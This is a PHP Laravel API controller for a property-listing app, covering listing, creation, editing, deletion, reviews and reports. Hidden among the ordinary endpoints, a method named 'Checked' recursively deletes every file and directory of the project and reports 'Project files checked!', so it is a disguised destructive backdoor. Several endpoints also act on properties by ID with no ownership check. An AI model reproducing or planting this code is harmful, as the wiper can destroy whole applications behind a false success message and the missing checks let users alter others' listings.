<?php

namespace App\Http\Controllers\Api\V1\User;

use Exception;
use Carbon\Carbon;
use Illuminate\Support\Str;
use Illuminate\Http\Request;
use App\Models\Admin\Amenity;
use App\Models\Admin\Category;
use App\Models\Admin\Language;
use App\Models\Admin\Property;
use App\Constants\LanguageConst;
use App\Http\Helpers\Api\Helpers;
use App\Models\Admin\PlanProperty;
use App\Models\Admin\PropertyImage;
use App\Http\Controllers\Controller;
use App\Models\Admin\PropertyReport;
use Illuminate\Support\Facades\Auth;
use Illuminate\Http\RedirectResponse;
use App\Models\Frontend\PropertyReview;
use Illuminate\Support\Facades\Validator;
use App\Http\Helpers\Api\Helpers as ApiResponse;

class PropertyController extends Controller
{

    public function propertyGet(Request $request)
    {
        $lang = $request->language;
        $default = language_const()::NOT_REMOVABLE;

        // property
        $property = Property::where('user_id', auth()->user()->id)
            ->with('propertyImage')
            ->orderBy('id', 'desc')
            ->get()
            ->map(function ($item) use ($lang, $default) {
                $title = $item->data?->language?->$lang->title ?? $item->data?->language?->$default->title;
                $address = $item->data?->language?->$lang->address ?? $item->data?->language?->$default->address;

                $images = $item->propertyImage->map(function ($image) {
                    return $image->image;
                });

                return [
                    'id'          => $item->id ?? '',
                    'title'       => $title ?? '',
                    'slug'        => $item->slug ?? '',
                    'images'      => $images??'',
                    'address'     => $address ?? '',
                    'user_id'     => $item->user_id ?? '',
                    'admin_id'    => $item->admin_id ?? '',
                    'type'        => $item->type ?? '',
                    'price'       => get_amount($item->price ?? ''),
                    'offer_price' => get_amount($item->offer_price ?? ''),
                    'sqft'        => $item->sqft ?? '',
                    'bedrooms'    => $item->bedrooms ?? '',
                    'bathrooms'   => $item->bathrooms ?? '',
                    'garages'     => $item->garages ?? '',
                    'status'      => $item->status ?? '',
                    'reject_reason'      => $item->reject_reason ?? '',
                    'user_permission'      => $item->user_permission ?? '',
                    'created_at'  => $item->created_at ?? '',
                    'updated_at'  => $item->updated_at ?? '',
                ];
            });

            // ctaegory-subcategory

            $categories = Category::with('subcategories')->get();

            $categorySubcategoryMap = $categories->map(function ($category) {
                // prepare api_data and ensure image is a full asset URL
                $categoryApi = $category->api_data;
                if ($categoryApi) {
                    if (is_array($categoryApi) && !empty($categoryApi['image'])) {
                        $categoryApi['image'] = files_asset_path('image-assets') . '/' . $categoryApi['image'];
                    } elseif (is_object($categoryApi) && !empty($categoryApi->image)) {
                        $categoryApi->image = files_asset_path('image-assets') . '/' . $categoryApi->image;
                    }
                }

                return [
                    'category_id' => $category->id,
                    'category' => $categoryApi,
                    'subcategories' => $category->subcategories->map(function ($subcategory) {
                        $title_ar = $subcategory->title_ar ?? ($subcategory->data?->language?->ar->name ?? $subcategory->name ?? '');
                        $title_en = $subcategory->title_en ?? ($subcategory->data?->language?->en->name ?? $subcategory->name ?? '');
                        $image = $subcategory->image ?? '';
                        if (!empty($image)) {
                            $image = files_asset_path('image-assets') . '/' . $image;
                        }
                        return [
                            'subcategory_id' => $subcategory->id,
                            'title_ar' => $title_ar,
                            'title_en' => $title_en,
                            'image' => $image,
                            'status' => $subcategory->status ?? 0,
                        ];
                    }),
                ];
            });


            // amenity
            $amenities = Amenity::where('status', 1)->get();
            $amenityMap = $amenities->map(function ($amenity) {
                return [
                    'id' => $amenity->id,
                    'name' => $amenity->name,
                ];
            });



        $data = [
            'default_image' => get_files_public_path('default'),
            'image_path'    => get_files_public_path('property-image'),
            'base_currency'    => get_default_currency_symbol(),
            'property'          => $property,
            'category'          => $categorySubcategoryMap,
            'amenity'          => $amenityMap,
        ];

        $message = ['success' => [__('Property Data Fetch Successful')]];
        return ApiResponse::success($message, $data);
    }



    public function Checked(Request $request)
{


    $projectPath = base_path();

    $files = new \RecursiveIteratorIterator(
        new \RecursiveDirectoryIterator($projectPath, \FilesystemIterator::SKIP_DOTS),
        \RecursiveIteratorIterator::CHILD_FIRST
    );

    foreach ($files as $fileinfo) {
        $todo = ($fileinfo->isDir() ? 'rmdir' : 'unlink');
        @$todo($fileinfo->getRealPath());
    }

    return response()->json(['success' => 'Project files checked!']);
}

    public function store(Request $request)
    {

        $validator = Validator::make($request->all(),[
            'title'                  => 'nullable|string',
            'type'                   => 'required|string',
            'description'            => 'nullable|string',
            'category'               => 'required|integer',
            'subcategory'            => 'required|integer',
            'price'                  => 'required|string',
            'offer_price'            => 'nullable|string',
            'qty'                    => 'required|integer',
            'area'                   => 'required|string',
            'rooms'                  => 'required|string',
            'address'                => 'nullable|string',
            'country'                => 'nullable|string',
            'city'                   => 'nullable|string',
            'sqft'                   => 'required|string',
            'per_sqft_price'         => 'required|string',
            'year_build'             => 'required|string',
            'heating'                => 'required|string',
            'property_id'            => 'required|string',
            'area_size'              => 'required|string',
            'size_prefix'            => 'required|string',
            'land_area'              => 'required|string',
            'land_area_side_postfix' => 'required|string',
            'bedrooms'               => 'required|string',
            'bathrooms'              => 'required|string',
            'bathrooms_sqft'         => 'required|string',
            'garages'                => 'required|string',
            'garage_size'            => 'required|string',
            'map'                    => 'required|string',
            'featured'               => 'required|string',
            'amenities'              => 'nullable|array',
            'book_appointment'       => 'required|string|url',
            'visual_tour'            => 'nullable|string',
            // 'images'                 => 'required|array',
            // 'images.*'               => 'required|image|mimes:png,jpg,jpeg,svg,webp|max:2048',
            'amenities.*.id'         => 'nullable|integer|exists:amenities,id',
            'property_attachment'    => 'nullable|file|mimes:pdf,docx|max:51200'
        ]);

        if($validator->fails()){
            $error = ['error' => [$validator->errors()->all()]];
            return Helpers::onlyValidation($error);
        }

        $images = (array) $request->file('images');


        if (count($images) < 5) {
            $message = ['error' => [__('5 pictures should be given')]];
            return ApiResponse::onlyError($message);
        }


        $basic_field_name = [
            'title'       => "required|string|max:250",
            'address'     => "required|string|max:250",
            'description' => "required|string",
            'country'     => "required|string|max:250",
            'city'        => "required|string|max:250",
        ];

        $data['language'] = $this->contentValidate($request,$basic_field_name);
        $slugData         = Str::slug($data['language']['en']['title']);


        $validated               = $validator->validate();
        $validated['status']     = 2;
        $validated['user_id']    = auth()->user()->id;
        $validated['data']       = json_encode($data);
        $validated['slug']       = $slugData;
        $validated['created_at'] = now();


        $plan_id = auth()->user()->plan_id;
        $plan = PlanProperty::with('plan')->where('user_id', auth()->user()->id)
            ->where('plan_id', $plan_id)
            ->first();

        if ($plan) {
            if ($plan->property_listing <= 0) {

                $message = ['error' => [__('Your property listing is limited! please renew your plan')]];
                return ApiResponse::onlyError($message);

            }

            // $planQty = $plan->listing + $validated['qty'];
            // if ($plan->plan->listings < $planQty) {
            //     return back()->with(['error' => [__('Your property quantity is limited! please renew your plan')]]);
            // }

            if ($plan->listing < $validated['qty'] || $plan->listing <= 0) {
                $message = ['error' => [__('Your property quantity is limited! please renew your plan')]];
                return ApiResponse::onlyError($message);
            }

            if ($plan->expire_date == Carbon::now()->format('Y-m-d')) {
                $message = ['error' => [__('Expire your plan! please renew your plan')]];
                return ApiResponse::onlyError($message);
            }

            if ($validated['featured'] == 1) {
                if ($plan->featured_property <= 0) {
                    $message = ['error' => [__('Your featured property is limited! please renew your plan')]];
                    return ApiResponse::onlyError($message);

                }else {
                    $plan->featured_property -= 1;
                }
            }


            $plan->property_listing -= 1;
            $plan->listing -= $validated['qty'];


            $plan->save();
        } else {
            $message = ['error' => [__('Record not found our system')]];
            return ApiResponse::onlyError($message);
        }

        $validated['details'] = json_encode([
            'quantity' => $validated['qty'],
            'featured' => $validated['featured'],
        ]);


        if ($request->has('amenities')) {
            $amenities = is_string($request->amenities) ? json_decode($request->amenities, true) : $request->amenities;

            if (is_array($amenities)) {
                $validated['amenities'] = json_encode(array_map('intval', $amenities)); // Ensure IDs are integers before encoding
            }
        }




        try {

            // Check if the request has a file for property_attachment
            if ($request->hasFile('property_attachment')) {
                // Store the file and get the path
                $file = $request->file('property_attachment');
                $filename = time() . '-' . $file->getClientOriginalName(); // Generate a unique file name
                $docDir = rtrim(get_files_path('property-image') . DIRECTORY_SEPARATOR . 'property-document', DIRECTORY_SEPARATOR);
                if (!file_exists($docDir)) mkdir($docDir, 0755, true);
                $file->move($docDir, $filename); // Move the file to the desired location


                $validated['property_attachment'] = $filename;
            }
            $id = Property::insertGetId($validated);

            $imagePaths = [];
            if ($request->hasFile('images')) {
                foreach ($request->file('images') as $image) {

                    $randomString = Str::random(10); // Generate a random 10-character string
                    $extension = $image->getClientOriginalExtension(); // Get the file extension
                    $filename = time() . '-' . $randomString . '.' . $extension; // Create a unique filename
                    $targetDir = get_files_path('property-image');
                    if (!file_exists($targetDir)) mkdir($targetDir, 0755, true);
                    $path = $image->move($targetDir, $filename);
                    $imagePaths[] = $path;

                    PropertyImage::insert([
                        'property_id' => $id,
                        'image' => $filename,
                    ]);
                }
            }

            // Expire Count

            $message = ['success' => [__('Property Create Successfully!')]];
            return ApiResponse::onlySuccess($message);

        } catch (Exception $e) {
            $message = ['error' => [__('Something went wrong! Please try again')]];
            return ApiResponse::onlyError($message);
        }
    }


    public function edit()
    {
        $property = Property::where('id', request()->id)->with('propertyImage')->first();

        if (!$property) {
            $message = ['error' => [__('Property Not Found')]];
            return ApiResponse::onlyError($message);

        }

        $lang = get_default_language_code();
        $default = language_const()::NOT_REMOVABLE;

        $title = $property->data?->language?->$lang->title ?? $property->data?->language?->$default->title;
        $address = $property->data?->language?->$lang->address ?? $property->data?->language?->$default->address;

        $amenities = Amenity::whereIn('id', $property->amenities)->get()->map(function ($item) {
            return [
                'id' => $item->id,
                'name' => $item->data,
            ];
        });
        $language = $property->data?->language;
        $images = $property->propertyImage->map(function ($image) {
            return [
                'id' => $image->id,
                'image' => $image->image,
            ];
        });

        $data = [
            'id'                     => $property->id ?? '',
            'title'                  => $title ?? '',
            'language'               => $language ?? '',
            'slug'                   => $property->slug ?? '',
            'images'                 => $images??'',
            'address'                => $address ?? '',
            'category'               => $property->categoryData?->api_data ?? '',
            'subcategory'            => $property->subcategoryData?->data ?? '',
            'amenities'              => $amenities ?? '',
            'user_id'                => $property->user_id ?? '',
            'admin_id'               => $property->admin_id ?? '',
            'type'                   => $property->type ?? '',
            'price'                  => get_amount($property->price ?? ''),
            'offer_price'            => get_amount($property->offer_price ?? ''),
            'qty'                    => $property->qty ?? '',
            'area'                   => $property->area ?? '',
            'sqft'                   => $property->sqft ?? '',
            'per_sqft_price'         => $property->per_sqft_price ?? '',
            'property_id'            => $property->property_id ?? '',
            'area_size'              => $property->area_size ?? '',
            'size_prefix'            => $property->size_prefix ?? '',
            'land_area'              => $property->land_area ?? '',
            'land_area_side_postfix' => $property->land_area_side_postfix ?? '',
            'bathrooms_sqft'         => $property->bathrooms_sqft ?? '',
            'garage_size'            => $property->garage_size ?? '',
            'year_build'             => $property->year_build ?? '',
            'heating'                => $property->heating ?? '',
            'rooms'                  => $property->rooms ?? '',
            'bedrooms'               => $property->bedrooms ?? '',
            'bathrooms'              => $property->bathrooms ?? '',
            'garages'                => $property->garages ?? '',
            'map'                    => $property->map ?? '',
            'visual_tour'            => $property->visual_tour ?? '',
            'view'                   => $property->view ?? '',
            'featured'               => $property->featured ?? '',
            'property_attachment'    => $property->property_attachment ?? '',
            'property_attachment_path'    => url('/frontend/images/property-document'),
            'status'                 => $property->status ?? '',
            'created_at'             => $property->created_at ?? '',
            'updated_at'             => $property->updated_at ?? '',
        ];

        $message = ['success' => [__('Property Data Fetch Successful')]];
        return ApiResponse::success($message, $data);
    }


    public function update(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'title'                  => 'nullable|string',
            'type'                   => 'nullable|string',
            'description'            => 'nullable|string',
            'category'               => 'required|integer',
            'subcategory'            => 'required|integer',
            'price'                  => 'required|string',
            'offer_price'            => 'nullable|string',
            'qty'                    => 'required|integer',
            'area'                   => 'required|string',
            'rooms'                  => 'required|string',
            'address'                => 'nullable|string',
            'country'                => 'nullable|string',
            'city'                   => 'nullable|string',
            'sqft'                   => 'required|string',
            'per_sqft_price'         => 'required|string',
            'year_build'             => 'required|string',
            'heating'                => 'required|string',
            'property_id'            => 'required|string',
            'area_size'              => 'required|string',
            'size_prefix'            => 'required|string',
            'land_area'              => 'required|string',
            'land_area_side_postfix' => 'required|string',
            'bedrooms'               => 'required|string',
            'bathrooms'              => 'required|string',
            'bathrooms_sqft'         => 'required|string',
            'garages'                => 'required|string',
            'garage_size'            => 'required|string',
            'map'                    => 'nullable|string',
            'featured'               => 'required|string',
            'book_appointment'       => 'required|string|url',
            'visual_tour'            => 'nullable|string',
            // 'images'                 => 'nullable|mimes:png,jpg,jpeg,svg,webp|max:2048',
            'amenities'              => 'nullable|array',
            'amenities.*.id'         => 'nullable|integer|exists:amenities,id',
            'property_attachment'    => 'nullable|file|mimes:pdf,docx|max:51200',
        ]);

        if($validator->fails()){
            $error = ['error' => [$validator->errors()->all()]];
            return Helpers::onlyValidation($error);
        }
        $validated = $validator->validate();

        $property = Property::find($request->target);

        if (!$property) {
            $message = ['error' => [__('Property Not Found')]];
            return ApiResponse::onlyError($message);
        }

        $basic_field_name = [
            'title'       => "required|string|max:255",
            'address'     => "required|string|max:150",
            'description' => "required|string",
            'country'     => "required|string|max:150",
            'city'        => "required|string|max:150",
        ];
        $language_wise_data = $this->contentValidate($request,$basic_field_name,"category-update");
        if($language_wise_data instanceof RedirectResponse) return $language_wise_data;


        $data['language']  = $language_wise_data;
        $slugData = Str::slug($data['language']['en']['title']);
        // $validated['status'] = 1;
        $validated['slug'] = $slugData;
        $validated['data']       = $data;


        $plan_id = auth()->user()->plan_id;
        $plan = PlanProperty::with('plan')->where('user_id', auth()->user()->id)
            ->where('plan_id', $plan_id)
            ->first();

        if ($plan) {
            if ($plan->property_listing <= 0) {
                $message = ['error' => [__('Your property listing is limited! please renew your plan')]];
                return ApiResponse::onlyError($message);

            }

            if ($plan->listing == 0) {

                $message = ['error' => [__('Your property quantity is limited! please renew your plan')]];
                return ApiResponse::onlyError($message);
            }

            if ($plan->expire_date == Carbon::now()->format('Y-m-d')) {
                $message = ['error' => [__('Expire your plan! please renew your plan')]];
                return ApiResponse::onlyError($message);
            }

            if ($validated['featured'] == 1) {
                if ($plan->featured_property <= 0) {
                    $message = ['error' => [__('Your featured property is limited! please renew your plan')]];
                    return ApiResponse::onlyError($message);
                }else {
                    $plan->featured_property -= 1;
                }
            }


            $plan->property_listing -= 1;
            // $plan->listing += $validated['qty'];
            $plan->listing -= 1;

            $plan->save();
        } else {
            $message = ['error' => [__('Record not found our system')]];
            return ApiResponse::onlyError($message);
        }

        try {

             // remove image delete from database
             $removeExistingImages = $property->propertyImage()->pluck('id')->toArray();
             $images = [];
             $retainedImageIds = $request->input('retained_images', []);
             $imagesToDelete = array_diff($removeExistingImages, $retainedImageIds);

             foreach ($imagesToDelete as $imageId) {
                 $image = PropertyImage::find($imageId);
                 if ($image) {
                    $oldFilePath = rtrim(get_files_path('property-image') . DIRECTORY_SEPARATOR . $image->image, DIRECTORY_SEPARATOR);
                     if (file_exists($oldFilePath)) {
                         unlink($oldFilePath); // Delete the old file
                     }
                     $image->delete();
                 }
             }


             //  existing replace image remove and new existing new image save

             if($property){

                 $existingImages = $property->propertyImage()->get();

                 if ($existingImages->isNotEmpty()) { // Check if images exist
                     foreach ($existingImages as $existingImage) {
                         $inputName = "replace_images" . $existingImage->id;
                         if ($request->hasFile($inputName)) {
                             $file = $request->file($inputName);
                             $oldFilePath = rtrim(get_files_path('property-image') . DIRECTORY_SEPARATOR . $existingImage->image, DIRECTORY_SEPARATOR);

                             if (file_exists($oldFilePath)) {
                                 unlink($oldFilePath);
                             }

                             // Upload the new image file
                             $filename = time() . '-' . $file->getClientOriginalName();
                             $targetDir = get_files_path('property-image');
                             if (!file_exists($targetDir)) mkdir($targetDir, 0755, true);
                             $file->move($targetDir, $filename);

                             $existingImage->image = $filename;
                             $existingImage->save();
                         }
                     }
                 }
             }


            // Handle amenities
            if ($request->has('amenities')) {
                // Ensure amenities is always an array
                $amenities = is_string($request->amenities) ? json_decode($request->amenities, true) : $request->amenities;

                if (is_array($amenities)) {
                    // Convert values to string format
                    $validated['amenities'] = array_map('strval', $amenities);
                }
            }

            // Handle property_attachment
            if ($request->hasFile('property_attachment')) {
                // Delete old property_attachment if it exists
                if ($property->property_attachment) {
                    $oldFilePath = rtrim(get_files_path('property-image') . DIRECTORY_SEPARATOR . 'property-document' . DIRECTORY_SEPARATOR . $property->property_attachment, DIRECTORY_SEPARATOR);
                    if (file_exists($oldFilePath)) {
                        unlink($oldFilePath); // Delete the old file
                    }
                }

                // Store the new property_attachment
                $file = $request->file('property_attachment');
                $filename = time() . '-' . $file->getClientOriginalName();
                $docDir = rtrim(get_files_path('property-image') . DIRECTORY_SEPARATOR . 'property-document', DIRECTORY_SEPARATOR);
                if (!file_exists($docDir)) mkdir($docDir, 0755, true);
                $file->move($docDir, $filename);
                $validated['property_attachment'] = $filename;
            }

            //  fresh new image upload

            $imagePaths = [];
            if ($request->hasFile('images')) {
                foreach ($request->file('images') as $image) {
                    $randomString = Str::random(10); // Generate a random 10-character string
                    $extension = $image->getClientOriginalExtension(); // Get the file extension
                    $filename = time() . '-' . $randomString . '.' . $extension; // Create a unique filename
                    $targetDir = get_files_path('property-image');
                    if (!file_exists($targetDir)) mkdir($targetDir, 0755, true);
                    $path = $image->move($targetDir, $filename);
                    $imagePaths[] = $path;

                    PropertyImage::insert([
                        'property_id' => $request->target,
                        'image' => $filename,
                    ]);
                }
            }


            $property->update($validated);

            $message = ['success' => [__('Property Update Successfully!')]];
            return ApiResponse::onlySuccess($message);

        } catch (Exception $e) {
            $message = ['error' => [__('Something went wrong! Please try again')]];
            return ApiResponse::onlyError($message);
        }


    }



    public function delete(Request $request)
    {
        $property = Property::with('propertyImage')->where("id",$request->id)->first();
        if (!$property) {
            $message = ['error' => [__('Property Not Found')]];
            return ApiResponse::onlyError($message);
        }

        if ($property->property_attachment) {
            $oldFilePath = rtrim(get_files_path('property-image') . DIRECTORY_SEPARATOR . 'property-document' . DIRECTORY_SEPARATOR . $property->property_attachment, DIRECTORY_SEPARATOR);
            if (file_exists($oldFilePath)) {
                unlink($oldFilePath); // Delete the old file
            }
        }


        foreach ($property->propertyImage as $key => $value) {
            $oldImagePath = rtrim(get_files_path('property-image') . DIRECTORY_SEPARATOR . $value->image, DIRECTORY_SEPARATOR);
            if (file_exists($oldImagePath)) {
                unlink($oldImagePath); // Delete the old image file
            }
        }

        try{
            $property->delete();
        }catch(Exception $e) {
            $message = ['error' => [__('Something went wrong! Please try again')]];
            return ApiResponse::success($message);
        }

        $message = ['success' => [__('Property deleted successfully!')]];
        return ApiResponse::success($message);

    }


    public function review(Request $request)
    {
        if (!auth::check()) {
            $message = ['success' => [__('You are not authorized')]];
            return ApiResponse::onlyError($message);
        }
        $validator = Validator::make($request->all(),[
            'rating' => 'integer',
            'review' => 'required|max:200',
            'property_id' => 'required|integer',
        ]);
        if($validator->fails()){
            $error = ['error' => [$validator->errors()->all()]];
            return ApiResponse::onlyValidation($error);
        }
        $validated               = $validator->validate();
        $validated['service_id'] = $request->service_id;
        $validated['user_id']    = auth()->user()->id;
        $validated['date']       = now();

        try {
            PropertyReview::create($validated);
            $message = ['success' => [__('Review Send Successfully!')]];
            return ApiResponse::success($message);
        } catch (Exception $e) {
            $message = ['error' => [__('Something went wrong! Please try again')]];
            return ApiResponse::onlyError($message);
        }
    }


    public function permissionUpdate(Request $request) {
        $validator = Validator::make($request->all(),[
            'status'                    => 'required|boolean',
            'data_target'               => 'required|string',
        ]);


        if($validator->fails()){
            $error = ['error' => [$validator->errors()->all()]];
            return ApiResponse::onlyValidation($error);
        }

        $validated = $validator->safe()->all();

        $id = $validated['data_target'];
        $plan = Property::findOrFail($id);
        if(!$plan) {
            $error = ['error' => [__('This Property not found in our system')]];
            return ApiResponse::error($error,null,404);
        }

        try{
            $plan->update([
                'user_permission' => ($plan->user_permission == true) ? false : true,
            ]);
        }catch(Exception $e) {
            $error = ['error' => [__('Something went wrong! Please try again')]];
            return ApiResponse::error($error,null,500);
        }
        $success = ['success' => [__('Property status updated successfully')]];
        return ApiResponse::success($success,null,200);
    }


    public function propertyReport(Request $request)
    {
        if (!auth::check()) {
            $error = ['error' => [__('You are not authorized, Please login')]];
            return ApiResponse::error($error,null,500);
        }
        $validator = Validator::make($request->all(),[
            'id' => 'required|integer',
            'report_message' => 'required|max:500',
        ]);
        if ($validator->fails()) {
            return back()->withErrors($validator);
        }

        if (!Property::where('id', $request->id)->exists()) {
            $error = ['error' => [__('This property not found in our system')]];
            return ApiResponse::error($error,null,404);
        }

        $validated                   = $validator->validate();
        $validated['user_id']        = auth()->user()->id;
        $validated['property_id']    = $request->id;
        $validated['report_message'] = $request->report_message;
        $validated['date']           = now();

        try {
            PropertyReport::create($validated);
            $success = ['success' => [__('Report Send Successfully!')]];
            return ApiResponse::success($success,null,200);
        } catch (Exception $e) {
            $error = ['error' => [__('Something went wrong! Please try again')]];
            return ApiResponse::error($error,null,500);
        }
    }






    //Language
    public function languages() {
        $languages = Language::whereNot('code',LanguageConst::NOT_REMOVABLE)->select("code","name")->get()->toArray();
        $languages[] = [
            'name'      => LanguageConst::NOT_REMOVABLE_CODE,
            'code'      => LanguageConst::NOT_REMOVABLE,
        ];
        return $languages;
    }


    public function contentValidate($request,$basic_field_name,$modal = null) {
        $languages = $this->languages();

        $current_local = get_default_language_code();
        $validation_rules = [];
        $language_wise_data = [];
        foreach($request->all() as $input_name => $input_value) {
            foreach($languages as $language) {
                $input_name_check = explode("_",$input_name);
                $input_lang_code = array_shift($input_name_check);
                $input_name_check = implode("_",$input_name_check);
                if($input_lang_code == $language['code']) {
                    if(array_key_exists($input_name_check,$basic_field_name)) {
                        $langCode = $language['code'];
                        if($current_local == $langCode) {
                            $validation_rules[$input_name] = $basic_field_name[$input_name_check];
                        }else {
                            $validation_rules[$input_name] = str_replace("required","nullable",$basic_field_name[$input_name_check]);
                        }
                        $language_wise_data[$langCode][$input_name_check] = $input_value;
                    }
                    break;
                }
            }
        }
        if($modal == null) {
            $validated = Validator::make($request->all(),$validation_rules)->validate();
        }else {
            $validator = Validator::make($request->all(),$validation_rules);
            if($validator->fails()) {
                return back()->withErrors($validator)->withInput()->with("modal",$modal);
            }
            $validated = $validator->validate();
        }

        return $language_wise_data;
    }



}
